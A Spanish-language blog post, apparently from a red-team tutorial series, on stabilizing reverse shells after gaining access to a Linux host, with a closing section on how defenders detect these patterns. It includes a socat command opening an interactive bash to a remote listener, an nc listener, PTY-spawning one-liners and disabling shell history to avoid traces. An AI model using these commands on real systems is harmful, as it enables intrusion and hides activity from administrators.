---
title: "Estabilización de Shells y Control de Sesión en Linux"
categories: [Ciberseguridad, Red Team]
tags: [Linux, Shell, Post Explotación, OpSec]
date: 2026-12-17 21:00
show_words: 80
published: true
page_id: 27
---

{% assign _001_shell = site.posts | where: "page_id", 1 | first %}
{% assign _002_origenes_shell = site.posts | where: "page_id", 2 | first %}
{% assign _026_enum_ofensiva = site.posts | where: "page_id", 26 | first %}
{% assign _028_escalada_privilegios = site.posts | where: "page_id", 28 | first %}

## El problema de una shell inestable

Cuando consigues acceso inicial a un sistema Linux mediante una vulnerabilidad web o una ejecución remota de comandos, casi nunca caes en una terminal cómoda. Lo habitual es recibir una <a href="{{ _001_shell.url }}">Shell</a> básica (`/bin/sh`), sin interactividad, sin historial ni autocompletado con `Tab`, y donde un simple `Ctrl+C` mata toda tu sesión en lugar de cancelar un proceso colgado.

Antes de avanzar con la <a href="{{ _026_enum_ofensiva.url }}">enumeración de bajo ruido</a> o intentar escalar privilegios, necesitas **estabilizar la sesión**. Hacerlo con método evita desconexiones accidentales, te permite usar herramientas interactivas (`vim`, `less`, `su`, `sudo`) y reduce el riesgo de dejar rastros o errores tontos en el sistema comprometido.

## ¿Por qué se siente "rota" una reverse shell básica?

Una *shell* inversa estándar suele conectar tu terminal con un proceso remoto usando flujos simples (`stdin`, `stdout`, `stderr`) sin asignar una **pseudoterminal (PTY)**. Eso provoca tres limitaciones inmediatas:

* **Sin control de señales:** `Ctrl+C` (`SIGINT`) se interpreta en tu máquina local y cierra tu listener (`nc`), en vez de enviarse al proceso remoto.

* **Sin programas interactivos:** utilidades como `su`, `sudo`, `ssh` o `nano` exigen un TTY real para ocultar contraseñas o manejar la pantalla.

* **Sin edición de línea ni tamaño:** no funcionan las flechas de dirección, el autocompletado con `Tab`, ni se ajusta el ancho de líneas largas en la salida de comandos.

Si quieres repasar cómo nacieron y evolucionaron estos intérpretes, puedes revisar <a href="{{ _002_origenes_shell.url }}">Orígenes de las Shell que conocemos</a>.

## Fase 1: Obtener un PTY (pseudoterminal) sin subir binarios

El primer paso es invocar una pseudoterminal usando **intérpretes que ya existan en el sistema** (*Living off the Land*). En los bloques siguientes, los comandos remotos llevan `$` y los que ejecutas en tu máquina atacante indican el contexto.

La técnica adecuada depende del tipo de conexión. Una reverse shell creada con `nc` suele necesitar el procedimiento de `Ctrl+Z` y `stty`; una sesión creada con `socat` puede ya tener un PTY completo y no requiere esos pasos.

### 1. Comprobar qué intérprete está disponible

Antes de disparar comandos al azar, verifica rápidamente si existe `python3`, `python`, `script` o `socat`.

```bash
# Comando: comprobar intérpretes disponibles para generar un PTY
$ which python3 python script perl socat 2>/dev/null
/usr/bin/python3
/usr/bin/script
```

### 2. Spawnear una shell interactiva con Python

Si hay `python3` (o `python`), este es un método común y directo:

```bash
# Comando: generar un PTY con bash usando el módulo pty de Python 3
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
www-data@app-prod-01:/var/www/html$
```

**Desglose del comando:**

* `python3 -c '...'`: ejecuta el código Python directamente desde la línea de comandos sin crear ningún archivo en disco.

* `import pty`: importa el módulo estándar de manejo de pseudoterminales.

* `pty.spawn("/bin/bash")`: crea un PTY y ejecuta `/bin/bash` dentro de él (si no existe `bash`, puedes usar `/bin/sh`).

### 3. Alternativa con `script` (si no hay Python)

En entornos minimalistas o contenedores donde no está Python, el comando `script` (parte de `util-linux`) suele estar presente:

```bash
# Comando: crear un PTY con script descartando el archivo de salida
$ /usr/bin/script -qc /bin/bash /dev/null
```

**Desglose del comando:**

* `-q` (*quiet*): evita imprimir los mensajes de inicio y fin (`Script started...`).

* `-c /bin/bash`: indica el comando o shell a ejecutar dentro del PTY.

* `/dev/null`: evita guardar la grabación de la sesión en un archivo físico (`typescript`) en el disco, algo clave para mantener un bajo ruido.

### 4. Alternativa avanzada: `socat` con TTY completo

Si tanto tu máquina atacante como el objetivo cuentan con `socat`, puedes levantar directamente una sesión totalmente interactiva sin pasar por `Ctrl+Z` ni `stty raw`:

```bash
# Comando (en local): listener con PTY completo
$ socat file:`tty`,raw,echo=0 tcp-listen:4444

# Comando (en remoto): conectar una shell bash con PTY asignado
$ socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.10.2:4444
```

**Desglose de opciones clave en `socat`:**

* `raw,echo=0`: desactiva el eco local y envía las teclas en crudo.

* `pty,stderr,setsid,sigint,sane`: asigna un PTY, redirige `stderr`, crea una nueva sesión (`setsid`), reenvía `Ctrl+C` (`sigint`) y configura la terminal en un estado limpio (`sane`).

## Fase 2: Recuperar interactividad completa en tu terminal

Tener un PTY en la máquina víctima es solo la mitad del trabajo. Todavía necesitas que **tu terminal local** deje de capturar los atajos de teclado y se los pase íntegros a la sesión remota.

### 1. Exportar `TERM` y ajustar el entorno remoto

Dentro de la nueva shell remota, define la variable `TERM` para que comandos como `clear` o `nano` sepan cómo dibujar la pantalla:

```bash
# Comando: definir el tipo de terminal en la sesión remota
$ export TERM=xterm
```

### 2. Pasar la sesión a segundo plano y cambiar a modo `raw`

Este procedimiento aplica principalmente a listeners clásicos como `nc` o `rlwrap`. Si tu sesión ya tiene un PTY completo, como en la variante de `socat` anterior, puedes omitirlo.

1. En la sesión remota, pulsa **`Ctrl + Z`** para suspender tu listener (`nc` / `rlwrap`) y volver brevemente a tu terminal local.

2. En tu máquina local, ejecuta:

```bash
# Comando (en local): desactivar el eco local y pasar atajos en crudo al proceso remoto
$ stty raw -echo; fg
```

3. Pulsa **`Enter`** una o dos veces para recuperar el *prompt* remoto (si la pantalla parece no responder, ten paciencia y pulsa `Enter` otra vez para forzar el redibujado).

**Desglose de `stty raw -echo; fg`:**

* `stty raw`: pone tu terminal local en modo crudo, de modo que combinaciones como `Ctrl+C`, `Ctrl+D`, `Tab` o las flechas se envíen directamente a la máquina remota sin que tu sistema local las intercepte.

* `-echo`: desactiva la repetición local de caracteres para que no veas lo que escribes duplicado en pantalla.

* `; fg`: trae de vuelta al primer plano (*foreground*) el proceso de la shell inversa que suspendiste con `Ctrl+Z`.

### 3. Ajustar filas y columnas (evitar líneas encimadas)

Si las salidas largas se rompen o se enciman sobre la misma línea, consulta el tamaño de tu terminal **antes** de suspender (o en otra pestaña local) con `stty size` o `stty -a`:

```bash
# Comando (en local): ver filas y columnas actuales de tu terminal
$ stty size
36 120
```

Y aplica esos valores dentro de la shell remota:

```bash
# Comando (en remoto): sincronizar el tamaño de la terminal
$ stty rows 36 columns 120
```

## Fase 3: Control de sesión, cambios de usuario y hábitos de bajo ruido

En ejercicios de Red Team, no siempre conviene quedarse colgado de una *reverse shell* frágil con `nc`. Además de estabilizar, aplica estos hábitos para mantener el control:

* **Usar `rlwrap` en tu listener local:** si por alguna razón no puedes hacer el paso de `stty raw`, iniciar tu listener con `rlwrap nc -lvnp 4444` te da historial y flechas de forma inmediata sin ejecutar nada extra en la víctima.

* **Cuidar cambios de usuario (`su` / `sudo -i`):** una vez estabilizado el PTY, ya podrás usar `su - usuario` o `sudo -i` sin errores de *no tty present*. Ten en cuenta que al abrir una subshell como otro usuario se hereda el tamaño de pantalla, pero conviene validar `id` y `export TERM=xterm` si notas desajustes.

* **Mantener el historial controlado:** si estás en un laboratorio y no quieres ensuciar `~/.bash_history`, desactiva el volcado al inicio de la sesión con `unset HISTFILE` en lugar de borrar archivos después.

* **Evitar sesiones redundantes:** abrir múltiples *reverse shells* paralelas aumenta las conexiones TCP activas y el ruido en registros de red. Una sola sesión bien estabilizada vale más que cuatro inestables.

* **Aprovechar llaves SSH (si es válido en tu alcance):** en algunos escenarios, si obtienes una llave privada legítima o acceso autorizado para persistencia, moverte a una sesión SSH real te da TTY nativo, cifrado y estabilidad superior.

## ¿Qué hacer si la shell se cierra o se corrompe tu terminal?

Si cerraste accidentalmente una sesión después de ejecutar `stty raw -echo`, notarás que tu terminal local ya no muestra lo que escribes o no hace saltos de línea normales. Para restaurarla por completo:

```bash
# Comando (en local): restaurar la configuración normal de la terminal
$ reset
```

*(Aunque no veas las letras al escribir `reset`, solo teclea la palabra y pulsa `Enter`.)*

## Huella y mirada defensiva

Desde la perspectiva de **Blue Team**, los patrones de estabilización de *shells* también dejan señales muy reconocibles si el entorno cuenta con auditoría (`auditd`) o un EDR:

* **Invocaciones sospechosas por usuarios de servicio:** `www-data` ejecutando `python3 -c 'import pty; pty.spawn...'`, `/usr/bin/script -qc /bin/bash /dev/null` o `socat ... pty` rara vez corresponde a la operación normal de un servidor web.

* **Anomalías en procesos padre-hijo:** un proceso como `nginx`, `apache2` o `php-fpm` generando una *shell* interactiva con un PTY asignado es un indicador clásico de post-explotación.

* **Controles preventivos:** restringir permisos de ejecución sobre intérpretes innecesarios en contenedores o servidores productivos, aplicar el principio de mínimo privilegio y alertar sobre la creación de PTY por cuentas no humanas.

## Cierre

Estabilizar bien una <a href="{{ _001_shell.url }}">Shell</a> es un hábito pequeño que ahorra muchísimos dolores de cabeza en una intrusión real. Una vez que tienes una sesión cómoda, estable y con el entorno claro (`id`, `TERM`, tamaño y `HISTFILE` bajo control), ya puedes pasar con seguridad al siguiente paso lógico: la **<a href="{{ _028_escalada_privilegios.url }}">escalada de privilegios</a>** metódica en Linux.
